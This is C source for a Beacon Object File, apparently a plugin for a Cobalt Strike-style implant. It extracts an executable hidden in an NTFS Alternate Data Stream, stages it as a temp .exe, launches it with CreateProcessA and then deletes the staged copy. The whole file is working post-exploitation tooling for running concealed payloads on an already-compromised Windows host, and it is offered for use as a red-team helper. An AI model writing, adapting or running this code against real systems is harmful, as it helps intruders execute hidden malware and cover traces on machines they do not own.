/*
 * bof-ads-exec <target-file> <stream-name> [arguments]
 *
 * Execute the content of an NTFS Alternate Data Stream.  Windows does not
 * load a PE directly from an ADS path, so this BOF stages the stream into a
 * temporary file and starts that file.  The temp file is deleted after the
 * process exits (or after a short wait if it is long-running).
 *
 * If the host is monitored, the temp-file write and CreateProcess are both
 * visible; this is a convenience/living-off-the-stream helper, not a stealth
 * loader.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

void go(char *args, int alen)
{
    datap parser;
    char *target, *stream, *eargs = "";
    int tlen = 0, slen = 0, elen = 0;
    char ads[1200], tmpdir[MAX_PATH], tmppath[MAX_PATH + 64];
    HANDLE in, out;
    unsigned char buf[8192];
    DWORD got = 0, wrote = 0;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    DWORD wait;

    BeaconDataParse(&parser, args, alen);
    target = BeaconDataExtract(&parser, &tlen);
    stream = BeaconDataExtract(&parser, &slen);
    eargs  = BeaconDataExtract(&parser, &elen);
    if (!target || !target[0] || !stream || !stream[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: ads-exec <target-file> <stream-name> [arguments]\n");
        return;
    }
    if (!eargs) eargs = "";

    bof_strncpy(ads, target, sizeof(ads));
    bof_strncat(ads, ":", sizeof(ads) - bof_strlen(ads) - 1);
    bof_strncat(ads, stream, sizeof(ads) - bof_strlen(ads) - 1);

    in = KERNEL32$CreateFileA(ads, GENERIC_READ, FILE_SHARE_READ, NULL,
                              OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (in == INVALID_HANDLE_VALUE) {
        bof_error_win32("CreateFile(stream)", KERNEL32$GetLastError(),
                        "cannot open the alternate data stream");
        bof_error_context("ads", ads);
        return;
    }

    if (KERNEL32$GetTempPathA(MAX_PATH, tmpdir) == 0)
        bof_strncpy(tmpdir, "C:\\Windows\\Temp\\", sizeof(tmpdir));
    bof_strncpy(tmppath, tmpdir, sizeof(tmppath));
    bof_strncat(tmppath, "bofads_", sizeof(tmppath) - bof_strlen(tmppath) - 1);
    {
        char n[32];
        bof_itoa((unsigned long long)KERNEL32$GetCurrentProcessId(), n);
        bof_strncat(tmppath, n, sizeof(tmppath) - bof_strlen(tmppath) - 1);
        bof_strncat(tmppath, ".exe", sizeof(tmppath) - bof_strlen(tmppath) - 1);
    }

    out = KERNEL32$CreateFileA(tmppath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                               FILE_ATTRIBUTE_NORMAL, NULL);
    if (out == INVALID_HANDLE_VALUE) {
        bof_error_win32("CreateFile(temp)", KERNEL32$GetLastError(),
                        "cannot create the staging file");
        KERNEL32$CloseHandle(in);
        return;
    }

    for (;;) {
        if (!KERNEL32$ReadFile(in, buf, sizeof(buf), &got, NULL) || got == 0)
            break;
        if (!KERNEL32$WriteFile(out, buf, got, &wrote, NULL) || wrote != got)
            break;
    }
    KERNEL32$CloseHandle(in);
    KERNEL32$CloseHandle(out);

    BeaconPrintf(CALLBACK_OUTPUT, "================ ADS exec ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] staged %s -> %s\n", ads, tmppath);

    bof_memzero(&si, sizeof(si));
    bof_memzero(&pi, sizeof(pi));
    si.cb = sizeof(si);

    {
        char cmdline[2048];
        bof_strncpy(cmdline, tmppath, sizeof(cmdline));
        if (eargs[0]) {
            bof_strncat(cmdline, " ", sizeof(cmdline) - bof_strlen(cmdline) - 1);
            bof_strncat(cmdline, eargs, sizeof(cmdline) - bof_strlen(cmdline) - 1);
        }
        if (KERNEL32$CreateProcessA(tmppath, cmdline, NULL, NULL, FALSE,
                                    CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
            BeaconPrintf(CALLBACK_OUTPUT, "[+] started PID %lu\n",
                         (unsigned long)pi.dwProcessId);
            wait = KERNEL32$WaitForSingleObject(pi.hProcess, 3000);
            KERNEL32$CloseHandle(pi.hThread);
            KERNEL32$CloseHandle(pi.hProcess);
            if (wait == WAIT_OBJECT_0) {
                KERNEL32$SetFileAttributesA(tmppath, FILE_ATTRIBUTE_NORMAL);
                if (KERNEL32$DeleteFileA(tmppath))
                    BeaconPrintf(CALLBACK_OUTPUT, "[+] staging file deleted\n");
            } else {
                BeaconPrintf(CALLBACK_OUTPUT,
                             "[*] process still running; staging file kept at %s\n",
                             tmppath);
            }
        } else {
            bof_error_win32("CreateProcess", KERNEL32$GetLastError(),
                            "cannot start the staged ADS content");
        }
    }
}
